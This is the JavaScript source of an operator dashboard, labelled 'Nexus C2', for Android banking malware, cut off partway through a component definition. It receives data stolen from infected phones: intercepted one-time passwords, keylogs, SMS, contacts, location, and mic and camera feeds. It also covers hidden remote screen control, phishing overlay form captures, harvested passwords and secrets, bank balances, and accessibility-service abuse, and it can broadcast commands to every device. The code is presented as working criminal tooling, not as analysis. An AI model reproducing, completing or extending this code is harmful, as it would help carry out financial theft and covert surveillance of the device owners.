'use strict';
// ═══════════════════════════════════════════════════════════════════════════
//  Nexus C2 — Dashboard v7  ·  [K] rebuild
//  Fixes: FilesTab, Fetch buttons, HVNC Start/Stop, V2/DUPLO binary routing
// ═══════════════════════════════════════════════════════════════════════════

// High-frequency / internal commands — never show in feed or as toasts
const SILENT_UI_CMDS = new Set([
  'REQUEST_HIERARCHY',
  'PING', 'PONG', 'HEARTBEAT',
  'GET_FRAME', 'VNC_FRAME', 'SILENT_FRAME',
]);
const {
  createApp, reactive, ref, computed, watch,
  onMounted, onUnmounted, nextTick
} = Vue;

// ── Helpers ───────────────────────────────────────────────────────────────────
const esc    = s => String(s ?? '').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');
const tsAgo  = ts => {
  if (!ts) return '';
  const s = Math.floor((Date.now() - ts * 1000) / 1000);
  if (s < 5)    return 'now';
  if (s < 60)   return `${s}s ago`;
  if (s < 3600) return `${Math.floor(s/60)}m ago`;
  if (s < 86400)return `${Math.floor(s/3600)}h ago`;
  return `${Math.floor(s/86400)}d ago`;
};
const fmtTs  = ts => ts ? new Date(ts * 1000).toLocaleString('en', { hour12: false }) : '—';
const fmtNow = ()  => new Date().toLocaleTimeString('en', { hour12: false });
const fmtSize = b  => {
  if (!b) return '—';
  if (b < 1024)       return `${b} B`;
  if (b < 1048576)    return `${(b/1024).toFixed(1)} KB`;
  if (b < 1073741824) return `${(b/1048576).toFixed(1)} MB`;
  return `${(b/1073741824).toFixed(2)} GB`;
};

// ── API ───────────────────────────────────────────────────────────────────────
async function api(path, method = 'GET', body) {
  const opts = { method, headers: { 'Content-Type': 'application/json' } };
  if (body) opts.body = JSON.stringify(body);
  const res = await fetch(path, opts);
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return res.json();
}

// ── Global reactive store ─────────────────────────────────────────────────────
const S = reactive({
  devices:     {},
  selected:    null,
  activePane:  'devices',
  activeTab:   'info',
  otps:        [],
  feed:        [],
  connState:   'off',
  stats:       { online: 0, queued_cmds: 0, operators: 0, total: 0 },
  sidebarOpen: false,
  otpCount:    0,
  modal:       null,
  toasts:      [],
  activeMic:   null,
  activeCam:   null,
  hvncMode:    'vnc',    // 'vnc' | 'v2' | 'duplo'
});

function devName(id) {
  const d = S.devices[id];
  if (!d) return (id || '?').slice(0, 8);
  return d.alias || d.info?.model || d.info?.brand || id.slice(0, 8);
}

function sortedDevices(query = '') {
  const q = query.toLowerCase();
  return Object.values(S.devices)
    .filter(d => !q || devName(d.id).toLowerCase().includes(q) || d.id.toLowerCase().includes(q))
    .sort((a, b) => {
      if (a.online !== b.online) return a.online ? -1 : 1;
      return (b.last_seen || 0) - (a.last_seen || 0);
    });
}

// ── Toast ─────────────────────────────────────────────────────────────────────
function toast(msg, type = 'info') {
  const id = Date.now();
  S.toasts.push({ id, msg, type });
  setTimeout(() => { const i = S.toasts.findIndex(t => t.id === id); if (i !== -1) S.toasts.splice(i, 1); }, 3800);
}

// ── Modal ─────────────────────────────────────────────────────────────────────
function openModal(title, body, btns = []) { S.modal = { title, body, btns }; }
function closeModal() { S.modal = null; }

// ── WebSocket ─────────────────────────────────────────────────────────────────
let WS = null;

function sendWS(obj) { WS?.sendJson(obj); }

function initWS() {
  const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
  WS = new NexusWS(proto + location.host + '/ws/operator', {
    onOpen()    { S.connState = 'live'; },
    onClose()   { S.connState = 'off'; },
    onBinary(buf) {
      // Frame layout:
      //  Primary VNC:  0x01 prefix (from encodeVncFrame) or raw if no prefix
      //  V2 VNC:       0x02 prefix (added by hub forwardVncV2)
      // encodeVncFrame: [0x01][devId 36B][len 4B][ts 8B][JPEG]  → total 49B header
      // V2 frame:       [0x02][JPEG]
      if (!window._hvncViewer) return;
      const dv     = new DataView(buf);
      const prefix = dv.getUint8(0);

      if (prefix === 0x02) {
        // V2 frame
        const jpeg = buf.slice(1);
        window._hvncViewer.onFrame(jpeg, 0, true);
        return;
      }

      // Primary VNC frame — 49-byte header
      if (buf.byteLength < 49) return;
      const tsHi    = dv.getUint32(41);
      const tsLo    = dv.getUint32(45);
      const serverTs = tsHi * 0x100000000 + tsLo;
      const jpeg    = buf.slice(49);
      window._hvncViewer.onFrame(jpeg, serverTs, false);
    },
    onMessage(msg) { handleMessage(msg); },
  });
  S.connState = 'conn';
}

// ── Message handler ───────────────────────────────────────────────────────────
function handleMessage(msg) {
  switch (msg.type) {
    case 'init':
      S.devices = {};
      for (const d of (msg.devices || [])) S.devices[d.id] = d;
      if (msg.stats) Object.assign(S.stats, msg.stats);
      break;
    case 'device_online':
      if (!S.devices[msg.id]) S.devices[msg.id] = { id: msg.id };
      Object.assign(S.devices[msg.id], { online: true, info: msg.info || {} });
      feedAdd('📲', msg.id, 'Connected', 'green');
      S.stats.online = Object.values(S.devices).filter(d => d.online).length;
      break;
    case 'device_offline':
      if (S.devices[msg.id]) S.devices[msg.id].online = false;
      feedAdd('🔴', msg.id, 'Disconnected', 'red');
      S.stats.online = Object.values(S.devices).filter(d => d.online).length;
      break;
    case 'device_update':
      if (!S.devices[msg.id]) S.devices[msg.id] = { id: msg.id };
      if (msg.patch) Object.assign(S.devices[msg.id], msg.patch);
      if (msg.info)  Object.assign(S.devices[msg.id].info ??= {}, msg.info);
      break;
    case 'device_deleted':
      delete S.devices[msg.id];
      if (S.selected === msg.id) S.selected = null;
      break;
    case 'stats_tick':
      Object.assign(S.stats, { online: msg.online, queued_cmds: msg.queued_cmds, operators: msg.operators, total: msg.total });
      break;
    case 'keylog':
      feedAdd('⌨️', msg.id, `${msg.data?.app||'?'}: ${(msg.data?.text||'').slice(0,60)}`);
      document.dispatchEvent(new CustomEvent('nx:keylog', { detail: msg }));
      break;
    case 'notification':
      feedAdd('🔔', msg.id, `${msg.data?.app||''}: ${msg.data?.title||''}`);
      document.dispatchEvent(new CustomEvent('nx:notif', { detail: msg }));
      break;
    case 'otp_intercepted':
      S.otps.unshift(msg);
      S.otpCount++;
      feedAdd('🔑', msg.id, `OTP: ${msg.otp} (${msg.app})`, 'yellow');
      toast(`OTP from ${devName(msg.id)}: ${msg.otp}`, 'warn');
      break;
    case 'screenshot_new':
      feedAdd('📷', msg.id, 'New screenshot');
      document.dispatchEvent(new CustomEvent('nx:ss_new', { detail: msg }));
      break;
    case 'sms_update':
      feedAdd('💬', msg.id, `SMS (${msg.count})`);
      document.dispatchEvent(new CustomEvent('nx:sms', { detail: msg }));
      break;
    case 'contacts_update':
      document.dispatchEvent(new CustomEvent('nx:contacts', { detail: msg }));
      break;
    case 'calls_update':
      feedAdd('📞', msg.id, `Calls (${msg.count})`);
      document.dispatchEvent(new CustomEvent('nx:calls', { detail: msg }));
      break;
    case 'apps_update':
      document.dispatchEvent(new CustomEvent('nx:apps', { detail: msg }));
      break;
    case 'accounts_update':
      document.dispatchEvent(new CustomEvent('nx:accounts', { detail: msg }));
      break;
    case 'location_update':
      feedAdd('📍', msg.id, `${msg.lat?.toFixed(4)}, ${msg.lng?.toFixed(4)}`);
      document.dispatchEvent(new CustomEvent('nx:location', { detail: msg }));
      break;
    case 'file_update':
      document.dispatchEvent(new CustomEvent('nx:files', { detail: msg }));
      break;
    case 'detection_update':
      if (S.devices[msg.id]) {
        S.devices[msg.id].fin_count    = msg.fin_count;
        S.devices[msg.id].social_count = msg.social_count;
      }
      if (msg.fin_count > 0) feedAdd('💳', msg.id, `${msg.fin_count} financial app(s)`, 'yellow');
      break;
    case 'mic_chunk':
      document.dispatchEvent(new CustomEvent('nx:mic', { detail: msg }));
      break;
    case 'camera_frame':
      document.dispatchEvent(new CustomEvent('nx:cam', { detail: msg }));
      break;
    case 'silent_vnc_status':
      if (S.devices[msg.id]) S.devices[msg.id].vnc_active = !!msg.active;
      break;
    case 'device_status': {
      const d = S.devices[msg.id];
      if (d) {
        d.info = d.info || {};
        d.info.fg_pkg    = msg.pkg     || msg.package || '';
        d.info.fg_app    = msg.appName || '';
        d.info.is_locked = !!msg.locked;
        d.info.screen_on = !!msg.screenOn;
      }
      document.dispatchEvent(new CustomEvent('nx:device_status', { detail: msg }));
      break;
    }
    case 'bank_balance':
      feedAdd('💰', msg.id, `Balance: ${msg.balance || '?'} (${msg.pkg || ''})`, 'yellow');
      document.dispatchEvent(new CustomEvent('nx:bank_balance', { detail: msg }));
      break;
    case 'fake_call_status':
      feedAdd('📞', msg.id, `Fake call ${msg.status}: ${msg.callerName || ''}`,
        msg.status === 'ANSWERED' ? 'green' : '');
      toast(`Fake call ${msg.status} — ${msg.callerName || ''}`,
        msg.status === 'ANSWERED' ? 'success' : 'info');
      break;
    case 'screen_hierarchy':
      document.dispatchEvent(new CustomEvent('nx:hierarchy', { detail: { id: msg.id || msg.device_id, data: msg.data || msg } }));
      if (window._hvncViewer?.onHierarchy) window._hvncViewer.onHierarchy(msg.data || msg);
      break;
    case 'studio_form_data':
      feedAdd('🎯', msg.id, `Form captured (${msg.project_id || '?'})`, 'yellow');
      toast('Overlay form captured!', 'warn');
      document.dispatchEvent(new CustomEvent('nx:form_data', { detail: msg }));
      break;
    case 'unlock_sequence': case 'unlock':
      feedAdd('🔓', msg.id, 'Unlock sequence recorded', 'green');
      document.dispatchEvent(new CustomEvent('nx:unlock', { detail: msg }));
      break;
    case 'bypass_status': case 'bypass_update':
      document.dispatchEvent(new CustomEvent('nx:bypass', { detail: msg }));
      break;
    case 'cmd_queued':
      if (!SILENT_UI_CMDS.has(msg.cmd)) toast(`Queued: ${msg.cmd}`, 'info');
      break;
    case 'cmd_ack':
      if (msg.delivered && !SILENT_UI_CMDS.has(msg.cmd)) toast(`→ ${msg.cmd}`, 'success');
      break;
    case 'broadcast_ack':toast(`Broadcast "${msg.cmd}" → ${msg.sent} device(s)`, 'success'); break;
    case 'overlays_auto_armed':
      feedAdd('🎭', msg.dev_id, `${msg.count} overlay(s) armed`); break;
    case 'event':
      if (msg.evt !== 'heartbeat' && msg.evt !== 'pong') feedAdd('⚡', msg.id, msg.evt);
      break;

    // ── Password harvester ──────────────────────────────────────────────────
    case 'credential': {
      const c = msg.data || {};
      feedAdd('🔐', msg.id, `${c.app || c.pkg || '?'} · ${c.kind || 'password'}`, 'yellow');
      document.dispatchEvent(new CustomEvent('nx:credential', { detail: msg }));
      break;
    }

    // ── Deep scan secrets ───────────────────────────────────────────────────
    case 'secret_found': {
      const s = msg.data || {};
      feedAdd('💎', msg.id, `${s.kind || 'secret'}: ${String(s.value || '').slice(0, 40)}`, 'yellow');
      document.dispatchEvent(new CustomEvent('nx:secret', { detail: msg }));
      break;
    }

    // ── Unlock flow ─────────────────────────────────────────────────────────
    case 'unlock_request': {
      document.dispatchEvent(new CustomEvent('nx:unlock_request', { detail: msg }));
      if (msg.req?.status === 'pending')
        toast(`🔓 Password needed: ${devName(msg.id)} → ${msg.req.app || msg.req.pkg || '?'}`, 'warn');
      break;
    }
    case 'unlock_status': {
      document.dispatchEvent(new CustomEvent('nx:unlock_status', { detail: msg }));
      toast(`Unlock ${msg.ok ? 'SUCCESS' : 'FAILED'} — ${msg.app || msg.pkg || ''}`, msg.ok ? 'success' : 'warn');
      feedAdd(msg.ok ? '🔓' : '🔒', msg.id, `Unlock ${msg.ok ? 'ok' : 'failed'}: ${msg.app || msg.pkg || ''}`,
        msg.ok ? 'green' : 'red');
      break;
    }

    // ── Backups ─────────────────────────────────────────────────────────────
    case 'backup_update':
      document.dispatchEvent(new CustomEvent('nx:backup', { detail: msg }));
      if (msg.backup?.status === 'ready') {
        toast(`📦 Backup ready: ${msg.backup.name || msg.backup.id}`, 'success');
        feedAdd('📦', msg.id, `Backup ready (${msg.backup.size_h || ''})`, 'green');
      }
      break;
    case 'backup_progress':
      document.dispatchEvent(new CustomEvent('nx:backup_progress', { detail: msg }));
      break;
  }
}

// ── Feed ──────────────────────────────────────────────────────────────────────
function feedAdd(icon, devId, text, color = '') {
  S.feed.unshift({ icon, devId, text, color, ts: fmtNow() });
  if (S.feed.length > 300) S.feed.pop();
}

// ── Commands ──────────────────────────────────────────────────────────────────
function sendCmd(id, cmd, args = {}) {
  sendWS({ type: 'cmd', target: id, cmd, args });
  toast(`→ ${cmd}`, 'info');
}

// ═══════════════════════════════════════════════════════════════════════════
//  COMPONENTS
// ═══════════════════════════════════════════════════════════════════════════

const ToastContainer = {
  template: `
    <div class="toast-container">
      <transition-group name="toast">
        <div v-for="t in toasts" :key="t.id" :class="['toast', t.type]">{{ t.msg }}</div>
      </transition-group>
    </div>`,
  computed: { toasts() { return S.toasts; } }
};

const Modal = {
  template: `
    <div v-if="modal" class="modal-backdrop open" @click.self="closeModal()">
      <div class="modal">
        <div class="modal-header">
          <span class="modal-title">{{ modal.title }}</span>
          <button class="modal-close" @click="closeModal()">✕</button>
        </div>
        <div class="modal-body" v-html="modal.body"></div>
        <div class="modal-footer">
          <button class="btn btn-ghost btn-sm" @click="closeModal()">Cancel</button>
          <button v-for="b in modal.btns" :key="b.label" :class="['btn','btn-sm', b.cls||'btn-primary']" @click="b.fn()">{{ b.label }}</button>
        </div>
      </div>
    </div>`,
  computed: { modal() { return S.modal; } },
  methods:  { closeModal }
};

const Sidebar = {
  template: `
    <aside :class="['sidebar', { open: sidebarOpen }]">
      <div class="sidebar-logo">
        <div class="logo-icon">⬡</div>
        <div><div class="logo-text">NEXUS</div><div class="logo-ver">C2 v7.0</div></div>
        <button class="sidebar-close" @click="sidebarOpen = false">✕</button>
      </div>
      <nav class="sidebar-nav">
        <div class="nav-section">Monitor</div>
        <div v-for="item in nav" :key="item.pane"
             :class="['nav-item', { active: activePane === item.pane }]"
             @click="switchPane(item.pane)">
          <span class="nav-icon">{{ item.icon }}</span>
          <span class="nav-label">{{ item.label }}</span>
          <span v-if="item.pane === 'devices' && onlineCount > 0" class="nav-badge green">{{ onlineCount }}</span>
          <span v-if="item.pane === 'otp' && otpCount > 0" class="nav-badge yellow">{{ otpCount }}</span>
        </div>
      </nav>
      <div class="sidebar-footer">
        <div class="conn-indicator">
          <div :class="['conn-dot', connState]"></div>
          <span>{{ connLabel }}</span>
        </div>
        <div class="conn-stats">
          <span>Ops: {{ stats.operators }}</span>
          <span>Q: {{ stats.queued_cmds }}</span>
        </div>
      </div>
    </aside>`,
  computed: {
    sidebarOpen: { get() { return S.sidebarOpen; }, set(v) { S.sidebarOpen = v; } },
    activePane()  { return S.activePane; },
    connState()   { return S.connState; },
    stats()       { return S.stats; },
    onlineCount() { return S.stats.online; },
    otpCount()    { return S.otpCount; },
    connLabel()   { return { live:'Connected', conn:'Connecting…', off:'Offline' }[S.connState] || 'Offline'; },
    nav() {
      return [
        { pane:'devices',    icon:'📱', label:'Devices'          },
        { pane:'feed',       icon:'⚡', label:'Live Feed'        },
        { pane:'otp',        icon:'🔑', label:'OTP Intercepts'   },
        { pane:'hvnc',       icon:'🖥',  label:'HVNC Viewer'      },
        { pane:'keylogs',    icon:'⌨️', label:'All Keylogs'      },
        { pane:'detections', icon:'💳', label:'Detections'       },
        { pane:'overlays',   icon:'🎭', label:'Overlays'         },
        { pane:'bypass',     icon:'🔓', label:'A11y Bypass'      },
        { pane:'passwords',  icon:'🔐', label:'Passwords'        },
        { pane:'secrets',    icon:'💎', label:'Deep Scan'        },
        { pane:'backups',    icon:'📦', label:'Backups'          },
        { pane:'settings',   icon:'⚙️', label:'Settings'         },
      ];
    }
  },
  methods: { switchPane(id) { S.activePane = id; S.sidebarOpen = false; } }
};

const Header = {
  template: `
    <div class="header">
      <button class="hamburger" @click="S.sidebarOpen = true">☰</button>
      <div class="header-title">{{ paneTitle }}</div>
      <div class="stat-pill green"><span>Online</span><span class="val">{{ stats.online }}</span></div>
      <div class="stat-pill"><span>Total</span><span class="val">{{ stats.total || totalCount }}</span></div>
      <div class="stat-pill yellow"><span>Queue</span><span class="val">{{ stats.queued_cmds }}</span></div>
    </div>`,
  setup() {
    const paneTitle = computed(() => ({
      devices:'Devices', hvnc:'HVNC Viewer', otp:'OTP Intercepts',
      feed:'Live Feed', keylogs:'All Keylogs', detections:'App Detections',
      overlays:'Phishing Overlays', bypass:'A11y Bypass',
      passwords:'Password Harvester', secrets:'Deep Scan', backups:'Backups',
      settings:'Settings',
    })[S.activePane] || S.activePane);
    const stats      = computed(() => S.stats);
    const totalCount = computed(() => Object.keys(S.devices).length);
    return { S, paneTitle, stats, totalCount };
  }
};

// ── Device List ───────────────────────────────────────────────────────────────
const DeviceList = {
  template: `
    <div class="device-list-col">
      <div class="dl-header">
        <input v-model="q" type="search" class="form-input" placeholder="Search devices…">
        <button class="btn btn-ghost btn-sm btn-icon" title="Refresh" @click="reload()">↺</button>
      </div>
      <div class="dl-list">
        <div v-if="!list.length" class="empty-state">
          <div class="es-icon">📡</div>
          <div class="es-text">{{ q ? 'No matches' : 'Waiting for connections…' }}</div>
        </div>
        <div v-for="dev in list" :key="dev.id"
             :class="['device-row', { active: selected === dev.id }]"
             @click="select(dev.id)">
          <div class="dr-left"><div :class="['dot', dev.online ? 'on' : 'off']"></div></div>
          <div class="dr-info">
            <div class="dr-model">{{ name(dev.id) }}</div>
            <div class="dr-sub">{{ sub(dev) }}</div>
          </div>
          <div class="dr-right">
            <div class="dr-time">{{ ago(dev.last_seen) }}</div>
            <div class="dr-badges">
              <span v-if="dev.fin_count > 0"    class="tag fin" >💳 {{ dev.fin_count }}</span>
              <span v-if="dev.social_count > 0"  class="tag soc" >💬 {{ dev.social_count }}</span>
              <span v-if="dev.vnc_active"         class="tag vnc-tag">👁</span>
            </div>
          </div>
        </div>
      </div>
    </div>`,
  setup() {
    const q        = ref('');
    const selected = computed(() => S.selected);
    const list     = computed(() => sortedDevices(q.value));
    const name     = id  => devName(id);
    const ago      = ts  => tsAgo(ts);
    const sub = dev => {
      const i = dev.info || {};
      return [i.android_version ? `Android ${i.android_version}` : null, i.country, dev.id.slice(0,8)].filter(Boolean).join(' · ');
    };
    const select = id => { S.selected = id; S.activeTab = 'info'; };
    const reload = () => location.reload();
    return { q, selected, list, name, ago, sub, select, reload };
  }
};

// ── Device Detail ─────────────────────────────────────────────────────────────
const DeviceDetail = {
  template: `
    <div class="device-detail-col">
      <div v-if="!dev" class="empty-state" style="height:100%">
        <div class="es-icon">👈</div>
        <div class="es-text">Select a device</div>
      </div>
      <template v-else>
        <div class="dd-header">
          <div>
            <div class="dd-title">
              <div :class="['dot', dev.online ? 'on' : 'off']"></div>
              {{ name }}
            </div>
            <div class="dd-sub mono">{{ dev.id }}</div>
          </div>
          <div class="dd-actions">
            <button class="btn btn-ghost btn-sm" @click="cmd('SNAP_SCREEN')">📷 Snap</button>
            <button class="btn btn-primary btn-sm" @click="openHVNC()">🖥 HVNC</button>
            <button class="btn btn-warning btn-sm" @click="openBypass()">🔓 Bypass</button>
            <button :class="['btn btn-sm', dev.online ? 'btn-danger' : 'btn-success']"
                    @click="dev.online ? cmd('SELF_DESTRUCT') : cmd('RECONNECT_CONNECTION')">
              {{ dev.online ? '💀 Kill' : '♻️ Revive' }}
            </button>
            <button class="btn btn-ghost btn-sm btn-icon" @click="deleteDev()">🗑</button>
          </div>
        </div>

        <div class="dd-tabs">
          <div v-for="t in tabs" :key="t.id"
               :class="['dd-tab', { active: activeTab === t.id }]"
               @click="activeTab = t.id">{{ t.label }}</div>
        </div>

        <div class="dd-content">
          <InfoTab     v-if="activeTab==='info'"     :dev="dev" :devId="devId" />
          <CmdTab      v-if="activeTab==='cmd'"      :devId="devId" />
          <KeylogTab   v-if="activeTab==='keylog'"   :devId="devId" />
          <SmsTab      v-if="activeTab==='sms'"      :devId="devId" />
          <CallsTab    v-if="activeTab==='calls'"    :devId="devId" />
          <ContactsTab v-if="activeTab==='contacts'" :devId="devId" />
          <AppsTab     v-if="activeTab==='apps'"     :devId="devId" />
          <AccountsTab v-if="activeTab==='accounts'" :devId="devId" />
          <LocationTab v-if="activeTab==='location'" :devId="devId" />
          <FilesTab    v-if="activeTab==='files'"    :devId="devId" />
          <NotifTab    v-if="activeTab==='notif'"    :devId="devId" />
          <SsTab       v-if="activeTab==='ss'"       :devId="devId" />
          <CameraTab   v-if="activeTab==='camera'"   :devId="devId" />
          <MicTab      v-if="activeTab==='mic'"      :devId="devId" />
          <LyTab       v-if="activeTab==='ly'"       :devId="devId" />
        </div>
      </template>
    </div>`,
  setup() {
    const devId     = computed(() => S.selected);
    const dev       = computed(() => devId.value ? S.devices[devId.value] : null);
    const name      = computed(() => devName(devId.value || ''));
    const activeTab = computed({ get() { return S.activeTab; }, set(v) { S.activeTab = v; } });
    const tabs = [
      { id:'info',     label:'Info'          },
      { id:'cmd',      label:'Commands'      },
      { id:'keylog',   label:'Keylogs'       },
      { id:'sms',      label:'SMS'           },
      { id:'calls',    label:'Calls'         },
      { id:'contacts', label:'Contacts'      },
      { id:'apps',     label:'Apps'          },
      { id:'accounts', label:'Accounts'      },
      { id:'location', label:'Location'      },
      { id:'files',    label:'Files'         },
      { id:'notif',    label:'Notifications' },
      { id:'ss',       label:'Screenshots'   },
      { id:'camera',   label:'Camera'        },
      { id:'mic',      label:'Mic'           },
      { id:'ly',       label:'LY Reader'     },
    ];
    function cmd(c, args = {}) { sendCmd(devId.value, c, args); }
    function openHVNC()   { S.activePane = 'hvnc'; }
    function openBypass() { S.activePane = 'bypass'; }
    async function deleteDev() {
      if (!confirm('Delete all data for this device?')) return;
      await api(`/api/devices/${devId.value}`, 'DELETE');
      S.selected = null;
      toast('Device deleted', 'success');
    }
    return { devId, dev, name, activeTab, tabs, cmd, openHVNC, openBypass, deleteDev };
  }
};

// ── InfoTab ───────────────────────────────────────────────────────────────────
const InfoTab = {
  template: `
    <div class="tab-scroll p-14">
      <table class="nx-table">
        <tr v-for="[k,v] in rows" :key="k">
          <td class="text-dim" style="width:130px">{{ k }}</td>
          <td class="mono">{{ v }}</td>
        </tr>
      </table>
      <div class="form-group" style="margin-top:14px">
        <label class="form-label">Set Alias</label>
        <div class="flex gap-8">
          <input v-model="alias" class="form-input" placeholder="Friendly name…">
          <button class="btn btn-primary btn-sm" @click="saveAlias()">Save</button>
        </div>
      </div>
    </div>`,
  props: ['dev', 'devId'],
  setup(props) {
    const alias = ref(props.dev?.alias || '');
    const rows  = computed(() => {
      const d = props.dev || {};
      const i = d.info  || {};
      return [
        ['ID',           props.devId],
        ['Alias',        d.alias || '—'],
        ['Model',        i.model || i.brand || '—'],
        ['Android',      i.android_version ? `Android ${i.android_version} (API ${i.sdk||'?'})` : '—'],
        ['CPU ABI',      i.abi || i.cpu_abi || '—'],
        ['Screen',       i.screen_w && i.screen_h ? `${i.screen_w}×${i.screen_h}` : '—'],
        ['Language',     i.language || '—'],
        ['Country',      i.country || '—'],
        ['Carrier',      i.carrier || '—'],
        ['IMEI',         i.imei || '—'],
        ['IP',           i.ip || i.local_ip || '—'],
        ['Battery',      i.battery != null ? `${i.battery}%` : '—'],
        ['Rooted',       i.rooted != null ? (i.rooted ? '✅ Yes' : '❌ No') : '—'],
        ['Accessibility',i.accessibility ? '✅ Active' : '—'],
        ['Admin',        i.device_admin ? '✅ Yes' : '—'],
        ['Foreground',   i.fg_app ? `${i.fg_app} (${i.fg_pkg||''})` : '—'],
        ['Screen',       i.screen_on != null ? (i.screen_on ? '☀ On' : '🌑 Off') : '—'],
        ['First seen',   d.first_seen ? new Date(d.first_seen*1000).toLocaleString() : '—'],
        ['Last seen',    d.last_seen  ? new Date(d.last_seen*1000).toLocaleString()  : '—'],
        ['Fin apps',     d.fin_count    || 0],
        ['Social apps',  d.social_count || 0],
      ];
    });
    async function saveAlias() {
      await api(`/api/devices/${props.devId}/alias`, 'PATCH', { alias: alias.value || null });
      if (S.devices[props.devId]) S.devices[props.devId].alias = alias.value || null;
      toast('Alias saved', 'success');
    }
    return { alias, rows, saveAlias };
  }
};

// ── CmdTab ────────────────────────────────────────────────────────────────────
const CmdTab = {
  template: `
    <div class="cmd-tab">
      <div class="cmd-toolbar">
        <input v-model="q" class="form-input" style="width:180px" placeholder="Filter commands…">
        <input v-model="rawCmd"  class="form-input mono" style="width:130px" placeholder="cmd name">
        <input v-model="rawArgs" class="form-input mono" style="width:180px" placeholder='{"key":"val"}'>
        <button class="btn btn-primary btn-sm" @click="quickSend()">Send</button>
        <button class="btn btn-ghost btn-sm" @click="broadcastDlg()">📡 Broadcast</button>
      </div>
      <div class="cmd-grid">
        <template v-for="cat in filtered" :key="cat.cat">
          <div class="cmd-cat">
            <div class="cmd-cat-header" :style="{color: cat.color}">{{ cat.icon }} {{ cat.cat }}</div>
            <div class="cmd-list">
              <div v-for="c in cat.cmds" :key="c.cmd" class="cmd-item"
                   @click="c.args&&c.args.length ? cmdModal(c) : send(c.cmd)">
                <div class="ci-dot" :style="{background: cat.color}"></div>
                <span>{{ c.label || c.cmd }}</span>
                <span v-if="c.args&&c.args.length" class="cmd-args-icon">⚙</span>
              </div>
            </div>
          </div>
        </template>
      </div>
    </div>`,
  props: ['devId'],
  setup(props) {
    const q        = ref('');
    const rawCmd   = ref('');
    const rawArgs  = ref('');
    const filtered = computed(() => {
      if (!q.value) return CMD_CATALOG;
      const lq = q.value.toLowerCase();
      return CMD_CATALOG.map(cat => ({
        ...cat,
        cmds: cat.cmds.filter(c => (c.label||c.cmd).toLowerCase().includes(lq))
      })).filter(cat => cat.cmds.length);
    });
    function send(cmd, args = {}) { sendCmd(props.devId, cmd, args); }
    function quickSend() {
      const cmd = rawCmd.value.trim();
      if (!cmd) return;
      let args = {};
      if (rawArgs.value.trim()) {
        try { args = JSON.parse(rawArgs.value); }
        catch { toast('Args JSON invalid', 'error'); return; }
      }
      send(cmd, args);
    }
    function cmdModal(cDef) {
      let formHtml = '';
      for (const a of cDef.args)
        formHtml += `<div class="form-group"><label class="form-label">${esc(a.key)}</label><input class="form-input" id="ca-${esc(a.key)}" value="${esc(a.def||'')}" placeholder="${esc(a.hint||'')}"></div>`;
      openModal(`Command: ${cDef.cmd}`, formHtml || '<p class="text-dim">No arguments.</p>', [{
        label: 'Send', cls: 'btn-primary', fn() {
          const args = {};
          for (const a of cDef.args) {
            const el = document.getElementById(`ca-${a.key}`);
            if (el?.value) args[a.key] = a.type === 'number' ? Number(el.value) : el.value === 'true' ? true : el.value === 'false' ? false : el.value;
          }
          send(cDef.cmd, args);
          closeModal();
        }
      }]);
    }
    function broadcastDlg() {
      openModal('Broadcast Command', `
        <div class="form-group"><label class="form-label">Command</label><input class="form-input" id="bc-cmd"></div>
        <div class="form-group"><label class="form-label">Args JSON</label><input class="form-input" id="bc-args" value="{}"></div>`, [{
        label: 'Broadcast', cls: 'btn-danger', fn() {
          const cmd = document.getElementById('bc-cmd')?.value?.trim();
          if (!cmd) return;
          let args = {};
          try { args = JSON.parse(document.getElementById('bc-args')?.value || '{}'); }
          catch { toast('Invalid JSON', 'error'); return; }
          sendWS({ type: 'broadcast_cmd', cmd, args });
          closeModal();
        }
      }]);
    }
    return { q, rawCmd, rawArgs, filtered, send, quickSend, cmdModal, broadcastDlg };
  }
};

// ── Generic table tab factory — WITH fetch button ─────────────────────────────
// opts: { emptyIcon, fetchCmd, fetchLabel, eventName, extraActions }
function makeTableTab(urlFn, headersFn, rowsFn, opts = {}) {
  return {
    template: `
      <div class="tab-scroll">
        <div class="tab-toolbar">
          <button v-if="fetchCmd" class="btn btn-primary btn-sm" @click="fetchFromDevice()" :disabled="fetching">
            {{ fetching ? '⏳ Fetching…' : '📡 ' + fetchLabel }}
          </button>
          <button class="btn btn-ghost btn-sm" @click="load()">🔄 Refresh DB</button>
          <span v-if="lastFetch" class="text-dim" style="font-size:10px;margin-left:8px">
            Last: {{ lastFetch }}
          </span>
        </div>
        <div v-if="loading" class="empty-state"><div class="es-icon">⏳</div></div>
        <div v-else-if="error" class="empty-state"><div class="es-text text-red">{{ error }}</div></div>
        <div v-else-if="!rows.length" class="empty-state">
          <div class="es-icon">{{ emptyIcon }}</div>
          <div class="es-text">No data — click Fetch to pull from device</div>
        </div>
        <div v-else class="nx-table-wrap">
          <div class="table-count text-dim" style="padding:6px 12px;font-size:10px">{{ rows.length }} row(s)</div>
          <table class="nx-table">
            <thead><tr><th v-for="h in headers" :key="h">{{ h }}</th></tr></thead>
            <tbody>
              <tr v-for="(row,i) in rows" :key="i">
                <td v-for="(cell,j) in row" :key="j" v-html="cell"></td>
              </tr>
            </tbody>
          </table>
        </div>
      </div>`,
    props: ['devId'],
    setup(props) {
      const loading   = ref(true);
      const fetching  = ref(false);
      const error     = ref('');
      const headers   = ref([]);
      const rows      = ref([]);
      const lastFetch = ref('');

      const fetchCmd   = opts.fetchCmd   || null;
      const fetchLabel = opts.fetchLabel || 'Fetch from Device';
      const emptyIcon  = opts.emptyIcon  || '📭';
      const eventName  = opts.eventName  || null;

      async function load() {
        loading.value = true; error.value = '';
        try {
          const data     = await api(urlFn(props.devId));
          headers.value  = headersFn(data);
          rows.value     = rowsFn(data);
          if (data?.ts) lastFetch.value = fmtTs(data.ts);
        } catch (e) { error.value = e.message; }
        loading.value = false;
      }

      async function fetchFromDevice() {
        if (!fetchCmd) return;
        fetching.value = true;
        sendCmd(props.devId, fetchCmd, {});
        // Wait up to 8s for data to arrive via WS event
        await new Promise(res => setTimeout(res, 2500));
        await load();
        fetching.value = false;
        toast(`${fetchLabel} done`, 'success');
      }

      onMounted(load);

      if (eventName) {
        const handler = e => { if (e.detail?.id === props.devId) load(); };
        document.addEventListener(eventName, handler);
        onUnmounted(() => document.removeEventListener(eventName, handler));
      }

      return { loading, fetching, error, headers, rows, lastFetch, fetchCmd, fetchLabel, emptyIcon, load, fetchFromDevice };
    }
  };
}

const SmsTab = makeTableTab(
  id => `/api/devices/${id}/sms`,
